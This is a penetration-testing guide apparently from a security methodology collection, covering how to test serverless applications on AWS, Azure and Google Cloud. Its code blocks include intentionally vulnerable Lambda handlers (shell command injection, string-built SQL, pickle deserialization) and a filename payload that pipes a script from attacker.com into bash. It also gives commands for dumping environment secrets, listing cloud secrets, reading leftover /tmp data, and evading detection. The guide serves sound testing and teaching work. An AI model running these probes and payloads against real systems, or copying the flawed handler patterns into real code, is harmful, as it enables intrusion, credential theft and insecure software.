# Serverless Application Security Testing

> **OWASP Mapping:** N/A
> **OWASP Top 10:** A05:2021 — Security Misconfiguration
> **CWE:** CWE-284
> **Detection Risk:** Low
> **Impact Risk:** High

---

## Strategic Overview

Serverless architectures (AWS Lambda, Azure Functions, Google Cloud Functions, Cloudflare Workers) have fundamentally changed application deployment by abstracting away infrastructure management. Functions execute in ephemeral containers triggered by events such as HTTP requests, queue messages, file uploads, or scheduled triggers. While serverless eliminates many traditional infrastructure vulnerabilities (OS patching, server hardening), it introduces a new class of security issues centered around event injection, overly permissive IAM roles, misconfigured API gateways, and data leakage between function invocations.

From a penetration testing perspective, serverless applications present unique challenges. Traditional reconnaissance techniques like port scanning are irrelevant. Instead, the attack surface shifts to API Gateway configurations, event source mappings, function permissions, and the trust boundaries between cloud services. The ephemeral nature of functions complicates persistent access, but the broad permissions commonly granted to functions can enable lateral movement across the cloud environment.

## Technical Deep-Dive

### Serverless Architecture Components

**Typical serverless web application stack:**
```
Client -> API Gateway -> Lambda Function -> DynamoDB/RDS
                |
                +-> S3 (static frontend)
                +-> Cognito (authentication)
                +-> SQS/SNS (async processing)
                +-> Step Functions (orchestration)
```

**Key components to assess:**
- API Gateway: request routing, authentication, authorization, throttling
- Functions: business logic, input handling, environment variables
- IAM roles: permissions granted to each function
- Event sources: what triggers the function and what data it receives
- Storage: databases, object stores, queues interacting with functions
- Layers: shared code and dependencies across functions

### API Gateway Misconfiguration Testing

**Authentication bypass:**
```bash
# Test endpoints without authentication headers
curl https://api-id.execute-api.region.amazonaws.com/prod/users

# Test with invalid/expired tokens
curl -H "Authorization: Bearer invalid_token" \
  https://api-id.execute-api.region.amazonaws.com/prod/users

# Test alternative stages (dev, staging may lack auth)
curl https://api-id.execute-api.region.amazonaws.com/dev/users
curl https://api-id.execute-api.region.amazonaws.com/staging/users
curl https://api-id.execute-api.region.amazonaws.com/v1/users

# Direct Lambda invocation URL (if function URL is enabled)
curl https://function-url-id.lambda-url.region.on.aws/
```

**HTTP method misconfiguration:**
```bash
# API Gateway may only restrict certain methods
curl -X GET  https://api.target.com/users      # 200 OK
curl -X POST https://api.target.com/users      # May bypass auth
curl -X PUT  https://api.target.com/users/1    # May lack authz

# ANY method catch-all may expose unintended functionality
curl -X PATCH https://api.target.com/admin/config
```

**Request validation bypass:**
```bash
# API Gateway request validators may be misconfigured
# Send requests with missing required parameters
curl -X POST https://api.target.com/orders -d '{}'

# Type confusion — send string where number expected
curl -X POST https://api.target.com/orders \
  -d '{"quantity": "99999999999999"}'

# Extra parameters (no strict schema validation)
curl -X POST https://api.target.com/users \
  -d '{"name": "test", "role": "admin", "internal": true}'
```

**CORS misconfiguration:**
```bash
# Check CORS headers
curl -X OPTIONS https://api.target.com/users \
  -H "Origin: https://evil.com" \
  -H "Access-Control-Request-Method: POST" -v

# Wildcard origin with credentials
# Access-Control-Allow-Origin: *
# Access-Control-Allow-Credentials: true  <- Dangerous combination
```

### Event Injection

Serverless functions receive events from various sources. Each event source has different trust levels and injection vectors.

**HTTP event injection (API Gateway to Lambda):**
```python
# Lambda handler receives the full API Gateway event
def handler(event, context):
    # event['body'] — user-controlled request body
    # event['queryStringParameters'] — URL parameters
    # event['headers'] — HTTP headers (some user-controlled)
    # event['pathParameters'] — URL path segments
    # event['requestContext'] — API Gateway metadata

    # Common vulnerability: trusting headers
    user_ip = event['headers'].get('X-Forwarded-For')  # Spoofable
    user_id = event['headers'].get('X-User-Id')         # If trusted without auth

    # Command injection via path parameter
    filename = event['pathParameters']['file']
    os.system(f"convert {filename} output.pdf")  # Injection point
```

**S3 event injection:**
```python
# Lambda triggered by S3 file upload
def handler(event, context):
    bucket = event['Records'][0]['s3']['bucket']['name']
    key = event['Records'][0]['s3']['object']['key']

    # Filename-based injection
    # Upload file named: "test;curl attacker.com/shell.sh|bash"
    os.system(f"process_file {key}")

    # Path traversal via object key
    # Upload with key: "../../../etc/passwd"
    local_path = f"/tmp/{key}"
    s3.download_file(bucket, key, local_path)
```

**SQS/SNS event injection:**
```python
# If the attacker can send messages to the queue
def handler(event, context):
    for record in event['Records']:
        message = json.loads(record['body'])
        # Message content is attacker-controlled if queue is accessible
        query = f"SELECT * FROM users WHERE id = '{message['user_id']}'"
        # SQL injection via queue message
```

### Function-Level Authorization Bypass

```bash
# Discover all API endpoints (from API Gateway export or documentation)
# Test each endpoint for authorization enforcement

# Direct function URL access (bypasses API Gateway auth)
# AWS Lambda function URLs:
curl https://abcdef.lambda-url.us-east-1.on.aws/

# Azure Functions:
curl https://myapp.azurewebsites.net/api/AdminFunction

# Azure Functions with code-based auth (check if default key is in URL)
curl "https://myapp.azurewebsites.net/api/AdminFunction?code=default_host_key"
```

**Authorization key exposure:**
```bash
# Azure Functions host keys in deployment artifacts
# AWS API Gateway API keys in client-side code
# Google Cloud Functions with --allow-unauthenticated flag

# Test for authorization header forwarding
# If function A calls function B, does it forward the user's auth?
# Or does it use its own service credentials (privilege escalation)?
```

### Cold Start Timing Attacks

```python
import requests
import time

# Cold start measurement
def measure_cold_start(url):
    # First request after idle period triggers cold start
    start = time.time()
    r = requests.get(url)
    cold_time = time.time() - start

    # Immediate second request hits warm container
    start = time.time()
    r = requests.get(url)
    warm_time = time.time() - start

    print(f"Cold: {cold_time:.3f}s, Warm: {warm_time:.3f}s")
    print(f"Delta: {cold_time - warm_time:.3f}s")

# Timing differences can reveal:
# - Different code paths (admin vs user — different function?)
# - Database initialization (different backends?)
# - Secret loading from vault services
# - Language/runtime (Node.js vs Python vs Java cold starts differ)
```

### Environment Variable Exposure

Serverless functions commonly store secrets in environment variables, which can be leaked through various means.

```python
# If you achieve code execution in a Lambda function:
import os
print(os.environ)

# Common sensitive environment variables:
# DATABASE_URL, DB_PASSWORD
# AWS_ACCESS_KEY_ID, AWS_SECRET_ACCESS_KEY (Lambda execution role creds)
# JWT_SECRET, API_KEY, ENCRYPTION_KEY
# STRIPE_SECRET_KEY, TWILIO_AUTH_TOKEN

# Lambda execution role credentials (always present):
# AWS_ACCESS_KEY_ID
# AWS_SECRET_ACCESS_KEY
# AWS_SESSION_TOKEN
# These provide access to whatever the Lambda's IAM role allows
```

**Environment variable leakage vectors:**
- Error messages that dump the environment
- Debug endpoints left in production
- `/tmp` directory containing cached data from previous invocations
- Logging misconfiguration (CloudWatch logging environment on startup)
- SSRF to cloud metadata endpoints returning function configuration

### Excessive Function Permissions

```bash
# If you obtain Lambda execution role credentials:
# Check what permissions the function has

aws sts get-caller-identity
aws iam list-attached-role-policies --role-name lambda-execution-role

# Common over-permissions:
# s3:* instead of s3:GetObject on specific bucket
# dynamodb:* instead of specific table access
# iam:* (catastrophic — full account takeover)
# secretsmanager:GetSecretValue on * (access all secrets)
# lambda:InvokeFunction on * (invoke other functions)

# Lateral movement via overly permissive Lambda role:
aws s3 ls
aws dynamodb scan --table-name users
aws secretsmanager list-secrets
aws lambda list-functions
aws lambda invoke --function-name admin-function output.json
```

### Serverless-Specific Injection

**Command injection through event data:**
```python
# Vulnerable: using event data in system commands
import subprocess

def handler(event, context):
    filename = event['queryStringParameters']['file']
    # Injection: ?file=test;env
    result = subprocess.run(f"cat /opt/data/{filename}", shell=True, capture_output=True)
    return {'statusCode': 200, 'body': result.stdout.decode()}
```

**SQL injection through event data:**
```python
def handler(event, context):
    user_id = event['pathParameters']['id']
    # Injection: /users/1 OR 1=1
    cursor.execute(f"SELECT * FROM users WHERE id = {user_id}")
```

**Deserialization through event payloads:**
```python
import pickle
import base64

def handler(event, context):
    # If the function deserializes user-provided data
    data = pickle.loads(base64.b64decode(event['body']))
    # Pickle deserialization leads to RCE
```

### Shared /tmp Directory Exploitation

Lambda functions reuse execution environments. The `/tmp` directory persists between invocations in the same container.

```python
import os
import glob

def handler(event, context):
    # Check for leftover data from previous invocations
    tmp_files = glob.glob('/tmp/**/*', recursive=True)
    print(f"Files in /tmp: {tmp_files}")

    # Previous invocations may have left:
    # - Database credentials
    # - Downloaded files with sensitive data
    # - Cached authentication tokens
    # - Temporary files with user data
    # - Decrypted secrets

    # Read previous invocation's data
    for f in tmp_files:
        if os.path.isfile(f):
            with open(f) as fh:
                print(f"{f}: {fh.read()[:500]}")
```

**Exploitation scenario:**
1. Invoke the target function normally — it processes data and caches in `/tmp`
2. Immediately invoke the same function again (same container reused)
3. Read `/tmp` contents from the previous invocation
4. Extract cached credentials, database connections, or user data

## Detection & Mitigation Awareness

**What defenders monitor:**
- CloudWatch/Application Insights for unusual function invocations
- API Gateway access logs for authentication bypass attempts
- IAM access patterns from Lambda execution roles
- Cold start anomalies suggesting probing
- Error rate spikes indicating injection testing
- Cross-function invocation chains

**Evasion considerations:**
- Serverless invocations are logged individually, making low-volume testing hard to distinguish
- Cold starts create natural variation that masks timing attacks
- Ephemeral containers leave no persistent artifacts for forensic analysis
- Function logs are typically in cloud logging services, not local files

**Common serverless security controls:**
- API Gateway authorizers (Lambda, Cognito, IAM)
- Function-level IAM with least-privilege roles
- Request validation at the API Gateway level
- VPC-attached functions for network isolation
- Secret management via Parameter Store/Secrets Manager
- Input validation within function code
- Dependency scanning for function packages

## Cross-References

- [Cloud Metadata Exploitation](../14-post-exploitation/cloud-metadata-exploitation.md) — Leveraging cloud metadata from serverless functions
- [REST API Testing](rest-api-testing.md) — API Gateway endpoint testing
- [Microservices Security](microservices-security.md) — Serverless in microservices context

## References

- OWASP Serverless Top 10
- AWS Lambda Security Best Practices (docs.aws.amazon.com)
- Azure Functions Security Documentation
- "Serverless Security" by Guy Podjarny and Ory Segal (O'Reilly)
- ServerlessGoat — Vulnerable serverless application (github.com/OWASP/Serverless-Goat)
- DIVA — Damn Insecure and Vulnerable App (serverless) (github.com/puresec/lambda-dvja)
